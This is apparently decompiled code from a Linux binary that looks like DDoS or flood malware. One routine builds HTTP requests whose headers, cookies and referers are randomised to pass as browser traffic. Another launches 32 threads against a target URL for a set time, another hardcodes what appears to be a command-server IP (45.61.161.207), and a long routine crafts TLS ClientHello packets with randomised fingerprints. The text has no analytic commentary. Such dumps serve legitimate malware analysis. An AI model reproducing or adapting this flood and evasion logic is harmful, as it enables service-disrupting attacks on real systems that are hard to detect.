            pcVar15 = "gzip, deflate, br";
            iVar7 = (int)((uVar10 & 0xffffffff) % 0xf);
          }
          if (iVar7 == 0) {
            pcVar15 = "identity";
          }
          iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"Accept-Encoding: %s\r\n",pcVar15);
          if (iVar7 == 0) {
            uVar10 = FUN_004059c5();
            pcVar15 = "close";
            if ((uint)((uVar10 & 0xffffffff) % 100) < (-(uint)(iVar9 == 0) & 0xffffffdd) + 0x4b) {
              pcVar15 = "keep-alive";
            }
            iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Connection: %s\r\n",pcVar15);
            if (iVar9 == 0) {
              uVar10 = FUN_004059c5();
              if ((int)((uVar10 & 0xffffffff) % 3) == 0) {
                uVar10 = FUN_004059c5();
                iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Cache-Control: max-age=%u\r\n",
                                     (uVar10 & 0xffffffff) % 0xe10);
                if (iVar9 != 0) goto LAB_00407868;
              }
              uVar10 = FUN_004059c5();
              if (((uVar10 & 1) != 0) ||
                 (iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Upgrade-Insecure-Requests: 1\r\n"),
                 iVar9 == 0)) {
                uVar8 = FUN_004059c5();
                uVar8 = uVar8 & 3;
                if (uVar8 == 0) {
                  pcVar15 = "empty";
                  if (!bVar2) {
                    uVar10 = FUN_004059c5();
                    pcVar15 = "image";
                    if ((uVar10 & 1) != 0) {
                      pcVar15 = "document";
                    }
                  }
                  pcVar13 = "Sec-Fetch-Dest: %s\r\n";
LAB_00407b24:
                  iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,pcVar13,pcVar15);
                  if (iVar9 != 0) goto LAB_00407868;
                }
                else {
                  if (uVar8 == 1) {
                    uVar10 = FUN_004059c5();
                    pcVar15 = "cors";
                    if ((uVar10 & 1) != 0) {
                      pcVar15 = "navigate";
                    }
                    pcVar13 = "Sec-Fetch-Mode: %s\r\n";
                    goto LAB_00407b24;
                  }
                  if (uVar8 == 2) {
                    uVar10 = FUN_004059c5();
                    pcVar15 = "cross-site";
                    if ((uVar10 & 1) != 0) {
                      pcVar15 = "same-origin";
                    }
                    pcVar13 = "Sec-Fetch-Site: %s\r\n";
                    goto LAB_00407b24;
                  }
                }
                if (bVar2) {
                  uVar10 = FUN_004059c5();
                  if ((uVar10 & 1) == 0) {
                    iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Origin: http://%s\r\n",puVar1);
LAB_00407bbc:
                    if (iVar9 != 0) goto LAB_00407868;
                  }
                }
                else {
                  uVar10 = FUN_004059c5();
                  if ((uVar10 & 1) == 0) {
                    uVar10 = FUN_004059c5();
                    pcVar15 = "login";
                    if ((uVar10 & 1) != 0) {
                      pcVar15 = "index.html";
                    }
                    iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Referer: http://%s/%s\r\n",puVar1
                                         ,pcVar15);
                    goto LAB_00407bbc;
                  }
                }
                uVar10 = FUN_004059c5();
                if ((int)((uVar10 & 0xffffffff) % 3) == 0) {
                  uVar5 = FUN_004059c5();
                  uVar6 = FUN_004059c5();
                  uVar10 = FUN_004059c5();
                  iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,
                                       "Cookie: __gid=%08x; phpsessid=%08x; uid=%u\r\n",
                                       uVar10 & 0xffffffff,uVar6,uVar5,uVar10);
                  if (iVar9 != 0) goto LAB_00407868;
                }
                if (bVar2) {
                  pcVar15 = "application/x-www-form-urlencoded";
                  if (bVar3) {
                    pcVar15 = "application/json";
                  }
                  iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Content-Type: %s\r\n",pcVar15);
                  if ((iVar9 != 0) ||
                     (iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"Content-Length: %zu\r\n",
                                           local_1c0), iVar9 != 0)) goto LAB_00407868;
                }
                iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"\r\n");
                if ((iVar9 == 0) &&
                   (((uVar5 = local_1a4, local_1c0 == 0 || (!bVar2)) ||
                    (iVar9 = FUN_004074cf(param_1,0x800,&local_1a4,"%s",local_100),
                    uVar5 = local_1a4, iVar9 == 0)))) goto LAB_00407cc1;
              }
            }
          }
        }
      }
    }
  }
LAB_00407868:
  uVar5 = 0xffffffff;
LAB_00407cc1:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar5;
  }
  FUN_0045c240();
}

// ---- FUN_00409ee0 @ 00409ee0 ----

void FUN_00409ee0(long param_1,ushort param_2,uint param_3)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined8 uVar6;
  long lVar7;
  undefined8 *puVar8;
  undefined4 *puVar9;
  long in_FS_OFFSET;
  bool bVar10;
  byte bVar11;
  undefined8 local_7d0 [32];
  undefined8 local_6d0 [32];
  undefined1 local_5d0 [512];
  undefined1 local_3d0 [64];
  uint local_390;
  long local_388;
  undefined1 local_380 [64];
  undefined4 local_340 [64];
  undefined4 local_240 [128];
  long local_40;
  
  bVar11 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00420140(0xd,1);
  puVar9 = local_340;
  for (lVar7 = 0x40; lVar7 != 0; lVar7 = lVar7 + -1) {
    *puVar9 = 0;
    puVar9 = puVar9 + (ulong)bVar11 * -2 + 1;
  }
  puVar9 = local_240;
  for (lVar7 = 0x80; lVar7 != 0; lVar7 = lVar7 + -1) {
    *puVar9 = 0;
    puVar9 = puVar9 + (ulong)bVar11 * -2 + 1;
  }
  iVar2 = thunk_FUN_0043ecd0(param_1,"http://",7);
  if (iVar2 == 0) {
    param_1 = param_1 + 7;
    bVar10 = true;
    bVar1 = false;
  }
  else {
    iVar2 = thunk_FUN_0043ecd0(param_1,"https://",8);
    bVar10 = iVar2 == 0;
    if (bVar10) {
      param_1 = param_1 + 8;
    }
    bVar1 = true;
  }
  puVar4 = (undefined *)thunk_FUN_0043ea70(param_1,0x2f);
  puVar5 = (undefined *)thunk_FUN_0043ea70(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 != (undefined *)0x0) goto LAB_0040a03e;
    FUN_004041e1(local_340,param_1);
    if (param_2 == 0) {
      uVar3 = (-(uint)!(bool)(bVar1 & bVar10) & 0xfffffe95) + 0x1bb;
    }
    else {
      uVar3 = (uint)param_2;
    }
  }
  else {
    if ((puVar4 != (undefined *)0x0) && (puVar4 <= puVar5)) {
LAB_0040a03e:
      iVar2 = (int)puVar4 - (int)param_1;
      if (0xff < iVar2) {
        iVar2 = 0xff;
      }
      FUN_0045c2a0(local_340,param_1,(long)iVar2,0x100);
      *(undefined1 *)((long)local_340 + (long)iVar2) = 0;
      uVar3 = (uint)param_2;
      if (param_2 == 0) {
        uVar3 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
      }
      goto LAB_0040a0c7;
    }
    iVar2 = (int)puVar5 - (int)param_1;
    if (0xff < iVar2) {
      iVar2 = 0xff;
    }
    FUN_0045c2a0(local_340,param_1,(long)iVar2,0x100);
    *(undefined1 *)((long)local_340 + (long)iVar2) = 0;
    uVar3 = FUN_004205e0(puVar5 + 1);
    if (((int)uVar3 < 1) && (uVar3 = (uint)param_2, param_2 == 0)) {
      uVar3 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
    }
    if (puVar4 != (undefined *)0x0) goto LAB_0040a0c7;
  }
  puVar4 = &DAT_00517e59;
LAB_0040a0c7:
  FUN_004041e1(local_240,puVar4);
  iVar2 = FUN_0040469f(local_340);
  if (iVar2 != 0) {
    uVar6 = FUN_0045c320(iVar2);
    FUN_004041e1(local_380,uVar6);
    FUN_004041e1(local_6d0,local_340);
    FUN_004041e1(local_5d0,local_240);
    FUN_004041e1(local_3d0,local_380);
    local_390 = uVar3;
    local_388 = FUN_00456800(0);
    local_388 = (ulong)param_3 + local_388;
    puVar8 = local_7d0;
    do {
      FUN_004345d0(puVar8,0,&LAB_00406314,local_6d0);
      puVar8 = puVar8 + 1;
    } while (puVar8 != local_6d0);
    lVar7 = 0;
    do {
      puVar8 = local_7d0 + lVar7;
      lVar7 = lVar7 + 1;
      FUN_00435750(*puVar8,0);
    } while (lVar7 != 0x20);
  }
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
}

// ---- FUN_0040a1bf @ 0040a1bf ----

undefined8 FUN_0040a1bf(undefined4 *param_1)

{
  undefined4 uVar1;
  
  if (param_1 != (undefined4 *)0x0) {
    *param_1 = 0x6f1a0002;
    uVar1 = FUN_0045c550("45.61.161.207");
    param_1[1] = uVar1;
    return 0;
  }
  return 0xffffffff;
}

// ---- FUN_0040b395 @ 0040b395 ----

void FUN_0040b395(undefined8 param_1,long param_2)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_0045b180(0x13e,param_1,param_2,0);
  if (lVar2 != param_2) {
    iVar1 = FUN_00459f30("/dev/urandom",0);
    if (-1 < iVar1) {
      FUN_00459ff0(iVar1,param_1,param_2);
      FUN_00459d80(iVar1);
      return;
    }
  }
  return;
}

// ---- FUN_0040c2b9 @ 0040c2b9 ----

void FUN_0040c2b9(long param_1,uint param_2,undefined8 param_3,undefined8 param_4)

{
  long in_FS_OFFSET;
  undefined8 local_30;
  undefined8 uStack_28;
  undefined8 local_20;
  undefined8 uStack_18;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if ((param_1 == 0) || ((param_2 & 0x20) == 0)) {
    local_30 = 0;
    uStack_28 = 0;
    local_20 = 0;
    uStack_18 = 0;
    FUN_0040bf4d(&local_30,0x20,param_3,0x20,param_4);
    if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
      return;
    }
  }
  else if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0040bf4d(param_1,0x20,param_3,0x20,param_4);
    return;
  }
  FUN_0045c240();
}

// ---- FUN_0040cb5b @ 0040cb5b ----

int * FUN_0040cb5b(undefined8 param_1,char *param_2,undefined4 param_3,int param_4,
                  undefined4 param_5)

{
  ulong *puVar1;
  undefined1 *puVar2;
  undefined8 *puVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  ushort uVar6;
  undefined1 *puVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  bool bVar10;
  undefined1 uVar11;
  char cVar12;
  byte bVar23;
  undefined2 uVar13;
  undefined2 uVar14;
  int iVar15;
  undefined4 uVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  ulong uVar20;
  ulong uVar21;
  int *piVar22;
  long lVar24;
  ulong uVar25;
  byte bVar26;
  ulong uVar27;
  long extraout_RDX;
  undefined8 extraout_RDX_00;
  long lVar28;
  ulong uVar29;
  undefined1 *puVar30;
  undefined1 *puVar31;
  undefined8 uVar32;
  undefined4 *puVar33;
  undefined4 *puVar34;
  char *pcVar35;
  undefined1 *puVar36;
  long lVar37;
  long lVar38;
  undefined4 *puVar39;
  int *piVar40;
  ulong uVar41;
  undefined8 uVar42;
  long lVar43;
  uint uVar44;
  undefined4 uVar45;
  long in_FS_OFFSET;
  byte bVar46;
  byte abStack_14224 [500];
  undefined1 auStack_14030 [15];
  undefined1 auStack_14021 [8165];
  byte abStack_1203c [73740];
  
  bVar46 = 0;
  puVar30 = &stack0xffffffffffffffd0;
  do {
    puVar31 = puVar30;
    *(undefined8 *)(puVar31 + -0x1000) = *(undefined8 *)(puVar31 + -0x1000);
    puVar30 = puVar31 + -0x1000;
  } while (puVar31 + -0x1000 != auStack_14030);
  *(undefined4 *)(puVar31 + -0x17b8) = param_5;
  *(undefined8 *)(puVar31 + 0x12ff0) = *(undefined8 *)(in_FS_OFFSET + 0x28);
  *(undefined8 *)(puVar31 + -0x1860) = 0x40cbbe;
  iVar15 = FUN_0045bf00(2,1,0);
  if (-1 < iVar15) {
    *(long *)(puVar31 + -0x1768) = (long)(param_4 / 1000);
    *(long *)(puVar31 + -0x1760) = (long)((param_4 % 1000) * 1000);
    *(undefined8 *)(puVar31 + -0x1860) = 0x40cc11;
    FUN_0045bec0(iVar15,1,0x15,puVar31 + -0x1768,0x10);
    *(undefined8 *)(puVar31 + -0x1860) = 0x40cc34;
    FUN_0045bec0(iVar15,1,0x14,puVar31 + -0x1768,0x10);
    *(undefined4 *)(puVar31 + -0x178c) = 1;
    *(undefined8 *)(puVar31 + -0x1860) = 0x40cc5f;
    FUN_0045bec0(iVar15,6,1,puVar31 + -0x178c,4);
    *(undefined2 *)(puVar31 + -0x1758) = 2;
    *(undefined8 *)(puVar31 + -0x1754) = 0;
    *(undefined4 *)(puVar31 + -0x174c) = 0;
    *(ushort *)(puVar31 + -0x1756) = CONCAT11((char)param_3,(char)((uint)param_3 >> 8));
    *(undefined8 *)(puVar31 + -0x1860) = 0x40cc91;
    uVar16 = FUN_0045c550(param_1);
    *(undefined4 *)(puVar31 + -0x1754) = uVar16;
    *(undefined8 *)(puVar31 + -0x1860) = 0x40cca8;
    iVar17 = FUN_0045bd70(iVar15,puVar31 + -0x1758,0x10);
    if (-1 < iVar17) {
      uVar29 = 0;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ccc8;
      FUN_0040b395(puVar31 + -0x1519,0x20);
      puVar31[-0x1519] = puVar31[-0x1519] & 0xf8;
      *(undefined8 *)(puVar31 + -0x14e9) = 0;
      *(undefined8 *)(puVar31 + -0x14e1) = 0;
      *(undefined8 *)(puVar31 + -0x14f9) = 9;
      puVar31[-0x14fa] = puVar31[-0x14fa] & 0x7f | 0x40;
      *(undefined8 *)(puVar31 + -0x14f1) = 0;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40cd25;
      FUN_00403398(puVar31 + -0x1519,puVar31 + -0x14d9,puVar31 + -0x14f9);
      puVar33 = (undefined4 *)(puVar31 + -0x1114);
      for (lVar24 = 0x40; lVar24 != 0; lVar24 = lVar24 + -1) {
        *puVar33 = 0;
        puVar33 = puVar33 + (ulong)bVar46 * -2 + 1;
      }
      if ((param_2 != (char *)0x0) && (*param_2 != '\0')) {
        *(undefined8 *)(puVar31 + -0x1860) = 0x40cd54;
        iVar17 = thunk_FUN_0043ecd0(param_2,"https://",8);
        if (iVar17 == 0) {
          param_2 = param_2 + 8;
        }
        else {
          *(undefined8 *)(puVar31 + -0x1860) = 0x40cd72;
          iVar17 = thunk_FUN_0043ecd0(param_2,"http://",7);
          if (iVar17 == 0) {
            param_2 = param_2 + 7;
          }
        }
        *(undefined8 *)(puVar31 + -0x1860) = 0x40cd87;
        lVar24 = thunk_FUN_0043ea70(param_2,0x2f);
        if (lVar24 == 0) {
          *(undefined8 *)(puVar31 + -0x1860) = 0x40cd99;
          uVar20 = thunk_FUN_0043ec50(param_2);
        }
        else {
          uVar20 = lVar24 - (long)param_2;
        }
        uVar29 = 0xff;
        if (uVar20 < 0x100) {
          uVar29 = uVar20;
        }
        pcVar35 = puVar31 + -0x1114;
        for (uVar20 = uVar29 & 0xffffffff; uVar20 != 0; uVar20 = uVar20 - 1) {
          *pcVar35 = *param_2;
          param_2 = param_2 + (ulong)bVar46 * -2 + 1;
          pcVar35 = pcVar35 + (ulong)bVar46 * -2 + 1;
        }
      }
      uVar44 = 0;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40cdc7;
      FUN_0040b395(puVar31 + -0x178f,1);
      bVar23 = (byte)puVar31[-0x178f] % 6;
      puVar31[-0x178f] = bVar23;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40cdf0;
      FUN_0040b395(puVar31 + -0x14b9,0x20);
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce02;
      FUN_0040b395(puVar31 + -0x178e,1);
      if (((puVar31[-0x178e] & 3) != 0) && (uVar44 = 0x20, (puVar31[-0x178e] & 3) == 1)) {
        uVar44 = 0x10;
      }
      lVar28 = (long)(int)uVar44;
      *(undefined1 **)(puVar31 + -0x1850) = puVar31 + -0x1499;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce39;
      FUN_0040b395(puVar31 + -0x1499,lVar28);
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce3e;
      uVar13 = FUN_0040b3eb();
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce46;
      uVar14 = FUN_0040b3eb();
      *(undefined2 *)(puVar31 + -0x1858) = uVar14;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce4f;
      uVar14 = FUN_0040b3eb();
      *(undefined2 *)(puVar31 + -0x17c0) = uVar14;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce5c;
      uVar14 = FUN_0040b3eb();
      *(undefined2 *)(puVar31 + -0x17b4) = uVar14;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40ce69;
      uVar14 = FUN_0040b3eb();
      *(undefined2 *)(puVar31 + -0x17b0) = uVar14;
      *(undefined8 *)(puVar31 + -0x1012) = *(undefined8 *)(puVar31 + -0x14b9);
      *(undefined8 *)(puVar31 + -0x100a) = *(undefined8 *)(puVar31 + -0x14b1);
      lVar24 = lVar28 + 0x25;
      *(undefined2 *)(puVar31 + -0x1014) = 0x303;
      puVar31[-0xff2] = (char)uVar44;
      *(undefined4 *)(puVar31 + -0x1002) = *(undefined4 *)(puVar31 + -0x14a9);
      *(undefined4 *)(puVar31 + -0xffe) = *(undefined4 *)(puVar31 + -0x14a5);
      *(undefined4 *)(puVar31 + -0xffa) = *(undefined4 *)(puVar31 + -0x14a1);
      *(undefined4 *)(puVar31 + -0xff6) = *(undefined4 *)(puVar31 + -0x149d);
      puVar30 = *(undefined1 **)(puVar31 + -0x1850);
      puVar36 = puVar31 + -0xff1;
      for (uVar20 = (ulong)uVar44; uVar20 != 0; uVar20 = uVar20 - 1) {
        *puVar36 = *puVar30;
        puVar30 = puVar30 + (ulong)bVar46 * -2 + 1;
        puVar36 = puVar36 + (ulong)bVar46 * -2 + 1;
      }
      if (*(int *)(&DAT_00519800 + (ulong)bVar23 * 0x118) != 0) {
        lVar24 = lVar28 + 0x27;
        puVar31[lVar28 + -0xfef] = (char)((ushort)uVar13 >> 8);
        puVar31[lVar28 + -0xfee] = (char)uVar13;
      }
      *(undefined1 **)(puVar31 + -0x1838) = puVar31 + -0x1014;
      lVar43 = (ulong)bVar23 * 0x118;
      iVar17 = *(int *)(&DAT_0051976c + (ulong)bVar23 * 0x118);
      puVar30 = puVar31 + -0x1014 + lVar24;
      for (lVar37 = 0; (int)lVar37 < iVar17; lVar37 = lVar37 + 1) {
        uVar13 = *(undefined2 *)(&DAT_00519740 + lVar37 * 2 + lVar43);
        *puVar30 = (char)((ushort)uVar13 >> 8);
        puVar30[1] = (char)uVar13;
        puVar30 = puVar30 + 2;
      }
      lVar37 = (long)iVar17;
      if (iVar17 < 0) {
        lVar37 = 0;
      }
      lVar37 = lVar37 * 2;
      *(long *)(puVar31 + -0x1820) = lVar24 + lVar37;
      *(long *)(puVar31 + -0x17a8) = lVar24 + 2 + lVar37;
      lVar38 = ((lVar24 + lVar37) - (lVar28 + 0x23)) + -2;
      puVar31[lVar28 + -0xff1] = (char)((ulong)lVar38 >> 8);
      puVar31[lVar28 + -0xff0] = (char)lVar38;
      puVar31[lVar37 + -0x1400c + lVar24 + 0x12ff8] = 1;
      puVar31[lVar37 + -0x1400b + lVar24 + 0x12ff8] = 0;
      *(long *)(puVar31 + -0x1840) = *(long *)(puVar31 + -0x1820) + 4;
      iVar17 = *(int *)(&DAT_00519798 + (ulong)bVar23 * 0x118);
      *(int *)(puVar31 + -0x1850) = iVar17;
      *(undefined8 *)(puVar31 + -0x1860) = 0x40cfe9;
      FUN_0045c2a0(puVar31 + -0x1608,&UNK_00519770 + lVar43,(long)iVar17 * 2,0x28);
      *(undefined8 *)(puVar31 + -0x1860) = 0x40cff9;
      FUN_0040b395(puVar31 + 0x2ff0,(long)iVar17);
      *(int *)(puVar31 + -0x17d0) = *(int *)(puVar31 + -0x1850) + -1;
      for (lVar24 = 0; iVar17 = (int)lVar24, iVar17 < *(int *)(puVar31 + -0x1850);
          lVar24 = lVar24 + 1) {
        if (*(short *)(puVar31 + -0x1608 + lVar24 * 2) == 0x15) {
          if (*(int *)(puVar31 + -0x17d0) != iVar17) {
            uVar13 = *(undefined2 *)(puVar31 + (long)*(int *)(puVar31 + -0x17d0) * 2 + -0x1608);
            *(undefined2 *)(puVar31 + (long)*(int *)(puVar31 + -0x17d0) * 2 + -0x1608) =
                 *(undefined2 *)(puVar31 + (long)iVar17 * 2 + -0x1608);
            *(undefined2 *)(puVar31 + (long)iVar17 * 2 + -0x1608) = uVar13;
          }
          break;
        }
      }
      for (lVar24 = (long)(*(int *)(puVar31 + -0x1850) + -2); 0 < (int)lVar24; lVar24 = lVar24 + -1)
      {
        uVar13 = *(undefined2 *)(puVar31 + lVar24 * 2 + -0x1608);
        lVar28 = (long)(int)((long)(ulong)(byte)puVar31[lVar24 + 0x2ff0] % (long)((int)lVar24 + 1));
        *(undefined2 *)(puVar31 + lVar24 * 2 + -0x1608) =
             *(undefined2 *)(puVar31 + lVar28 * 2 + -0x1608);
        *(undefined2 *)(puVar31 + lVar28 * 2 + -0x1608) = uVar13;
      }
      uVar20 = *(ulong *)(puVar31 + -0x1840);
      puVar31[-0x17ac] = uVar29 != 0;
      *(undefined8 *)(puVar31 + -0x1848) = 0;
      *(ulong *)(puVar31 + -0x17c8) = (ulong)bVar23 * 0x118;
      while (*(int *)(puVar31 + -0x1848) < *(int *)(puVar31 + -0x1850)) {
        uVar6 = *(ushort *)(puVar31 + *(long *)(puVar31 + -0x1848) * 2 + -0x1608);
        if (uVar6 == 0xaa) {
          if (*(long *)(puVar31 + -0x1848) == 0) {
            if (*(int *)(&DAT_00519810 + *(long *)(puVar31 + -0x17c8)) != 0) goto LAB_0040d18e;
            if (*(int *)(puVar31 + -0x17d0) != 0) goto switchD_0040d2bd_caseD_c;
LAB_0040d114:
            if (*(int *)(&DAT_00519814 + (ulong)bVar23 * 0x118) == 0) goto LAB_0040d171;
            puVar31[uVar20 - 0x1014] = (char)((uint)*(undefined4 *)(puVar31 + -0x17c0) >> 8);
            uVar11 = puVar31[-0x17c0];
          }
          else {
            if (*(int *)(puVar31 + -0x17d0) == *(int *)(puVar31 + -0x1848)) goto LAB_0040d114;
LAB_0040d171:
            if (*(int *)(&DAT_00519810 + *(long *)(puVar31 + -0x17c8)) == 0)
            goto switchD_0040d2bd_caseD_c;
LAB_0040d18e:
            puVar31[uVar20 - 0x1014] = (char)((uint)*(undefined4 *)(puVar31 + -0x1858) >> 8);
            uVar11 = puVar31[-0x1858];
          }
          puVar31[uVar20 - 0x1013] = uVar11;
LAB_0040d14c:
          puVar31[uVar20 - 0x1012] = 0;
          lVar24 = uVar20 + 4;
          puVar31[uVar20 - 0x1011] = 1;
          uVar20 = uVar20 + 5;
          goto LAB_0040d164;
        }
        if ((uVar6 == 0) && (puVar31[-0x17ac] != '\0')) {
          uVar41 = uVar20 + 9;
          puVar31[uVar20 - 0x1012] = (char)((uint)((int)uVar29 + 5) >> 8);
          cVar12 = (char)uVar29;
          puVar31[uVar20 - 0x1011] = cVar12 + '\x05';
          uVar25 = 0x1000;
          if (0xfff < uVar41) {
            uVar25 = uVar41;
          }
          lVar24 = uVar20 - 0x100b;
          puVar31[uVar20 - 0x1010] = (char)((uint)((int)uVar29 + 3) >> 8);
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0;
          puVar31[uVar20 - 0x100f] = cVar12 + '\x03';
          puVar31[uVar20 - 0x100e] = 0;
          puVar31[uVar20 - 0x100d] = 0;
          puVar31[uVar20 - 0x100c] = cVar12;
          uVar20 = uVar29 + uVar41;
          *(undefined8 *)(puVar31 + -0x1860) = 0x40d237;
          FUN_0045c2a0(puVar31 + lVar24,puVar31 + -0x1114,uVar29,uVar25 - uVar41);
          goto switchD_0040d2bd_caseD_c;
        }
        if (0x33 < uVar6) {
          if (uVar6 == 0x44cd) {
            if (*(int *)(puVar31 + -0x17b8) == 0) {
              puVar31[uVar20 - 0x1012] = 0;
              puVar31[uVar20 - 0x1011] = 3;
              puVar31[uVar20 - 0x1010] = 2;
              puVar31[uVar20 - 0x100f] = 0x68;
              uVar16 = *(undefined4 *)(&DAT_005197e4 + (ulong)bVar23 * 0x118);
              puVar31[uVar20 - 0x1014] = (char)((uint)uVar16 >> 8);
              puVar31[uVar20 - 0x1013] = (char)uVar16;
              lVar24 = uVar20 + 6;
              uVar20 = uVar20 + 7;
LAB_0040d945:
              puVar31[lVar24 + -0x1014] = 0x32;
            }
            goto switchD_0040d2bd_caseD_c;
          }
          if (uVar6 != 0xff01) {
            if ((uVar6 == 0xfe) && (*(int *)(&DAT_005197e8 + (ulong)bVar23 * 0x118) != 0)) {
              puVar31[uVar20 - 0x1014] = 0xfe;
              lVar24 = uVar20 - 0x100b;
              puVar31[uVar20 - 0x1013] = 0xd;
              puVar31[uVar20 - 0x1012] = 0;
              puVar31[uVar20 - 0x1011] = 0x15;
              puVar31[uVar20 - 0x1010] = 0;
              puVar31[uVar20 - 0x100f] = 0;
              puVar31[uVar20 - 0x100e] = 1;
              puVar31[uVar20 - 0x100d] = 0;
              puVar31[uVar20 - 0x100c] = 0;
              uVar20 = uVar20 + 0x19;
              *(undefined8 *)(puVar31 + -0x1860) = 0x40d9d0;
              FUN_0040b395(puVar31 + lVar24,0x10);
            }
            goto switchD_0040d2bd_caseD_c;
          }
          puVar31[uVar20 - 0x1014] = 0xff;
          puVar31[uVar20 - 0x1013] = 1;
          goto LAB_0040d14c;
        }
        if (uVar6 < 10) {
          if (uVar6 == 5) {
            puVar31[uVar20 - 0x1014] = 0;
            lVar24 = uVar20 + 8;
            puVar31[uVar20 - 0x1013] = 5;
            puVar31[uVar20 - 0x1012] = 0;
            puVar31[uVar20 - 0x1011] = 5;
            puVar31[uVar20 - 0x1010] = 1;
            puVar31[uVar20 - 0x100f] = 0;
            puVar31[uVar20 - 0x100e] = 0;
            puVar31[uVar20 - 0x100d] = 0;
            uVar20 = uVar20 + 9;
            goto LAB_0040d164;
          }
          goto switchD_0040d2bd_caseD_c;
        }
        switch(uVar6) {
        case 10:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 10;
          iVar17 = *(int *)(&DAT_00519804 + (ulong)bVar23 * 0x118);
          iVar18 = *(int *)(&DAT_005197ac + (ulong)bVar23 * 0x118);
          iVar19 = (iVar18 + 1) - (uint)(iVar17 == 0);
          puVar31[uVar20 - 0x1012] = (char)((uint)((iVar19 + 1) * 2) >> 8);
          puVar31[uVar20 - 0x1011] = (char)(iVar19 + 1) * '\x02';
          puVar31[uVar20 - 0x1010] = (char)((uint)(iVar19 * 2) >> 8);
          lVar24 = uVar20 + 6;
          puVar31[uVar20 - 0x100f] = (char)iVar19 * '\x02';
          if (iVar17 != 0) {
            uVar11 = puVar31[-0x17b4];
            puVar31[uVar20 - 0x100e] = (char)((uint)*(undefined4 *)(puVar31 + -0x17b4) >> 8);
            lVar24 = uVar20 + 8;
            puVar31[uVar20 - 0x100d] = uVar11;
          }
          puVar30 = (undefined1 *)(*(long *)(puVar31 + -0x1838) + lVar24);
          for (lVar28 = 0; (int)lVar28 < iVar18; lVar28 = lVar28 + 1) {
            uVar13 = *(undefined2 *)(&DAT_0051979c + lVar28 * 2 + lVar43);
            *puVar30 = (char)((ushort)uVar13 >> 8);
            puVar30[1] = (char)uVar13;
            puVar30 = puVar30 + 2;
          }
          lVar28 = (long)iVar18;
          if (iVar18 < 0) {
            lVar28 = 0;
          }
          uVar20 = lVar28 * 2 + lVar24;
          break;
        case 0xb:
          puVar31[uVar20 - 0x1014] = 0;
          lVar24 = uVar20 + 5;
          puVar31[uVar20 - 0x1013] = 0xb;
          puVar31[uVar20 - 0x1012] = 0;
          puVar31[uVar20 - 0x1011] = 2;
          puVar31[uVar20 - 0x1010] = 1;
          uVar20 = uVar20 + 6;
          goto LAB_0040d164;
        case 0xd:
          puVar31[uVar20 - 0x1014] = 0;
          puVar31[uVar20 - 0x1013] = 0xd;
          iVar17 = *(int *)(&DAT_005197c8 + (ulong)bVar23 * 0x118);
          puVar31[uVar20 - 0x1011] = (char)(iVar17 + 1) * '\x02';
          puVar31[uVar20 - 0x1010] = (char)((uint)(iVar17 * 2) >> 8);
          puVar31[uVar20 - 0x1012] = (char)((uint)((iVar17 + 1) * 2) >> 8);
          lVar24 = *(long *)(puVar31 + -0x1838);
          puVar31[uVar20 - 0x100f] = (char)iVar17 * '\x02';
          lVar24 = lVar24 + uVar20;
          for (lVar28 = 0; (int)lVar28 < iVar17; lVar28 = lVar28 + 1) {
            uVar13 = *(undefined2 *)(&DAT_005197b0 + lVar28 * 2 + lVar43);
            *(char *)(lVar24 + 7) = (char)uVar13;
            *(char *)(lVar24 + 6) = (char)((ushort)uVar13 >> 8);
            lVar24 = lVar24 + 2;
          }
          lVar24 = (long)iVar17;
          if (iVar17 < 0) {
            lVar24 = 0;
          }
          uVar20 = uVar20 + 6 + lVar24 * 2;
          break;
        case 0x10:
          *(undefined1 **)(puVar31 + -0x1828) = puVar31 + (uVar20 - 0x100e);
          *(undefined1 **)(puVar31 + -0x1830) = puVar31 + (uVar20 - 0x100f);
          uVar41 = uVar20 + 7;
          puVar30 = puVar31 + (uVar20 - 0x100d);
          puVar36 = puVar31 + (uVar20 - 0x1011);
          puVar2 = puVar31 + (uVar20 - 0x1010);
          if (*(int *)(&DAT_005197d0 + (ulong)bVar23 * 0x118) != 0) {
            puVar7 = *(undefined1 **)(puVar31 + -0x1830);
            puVar31[uVar20 - 0x1014] = 0;
            puVar31[uVar20 - 0x1013] = 0x10;
            puVar31[uVar20 - 0x1012] = 0;
            *puVar36 = 5;
            *puVar2 = 0;
            *puVar7 = 3;
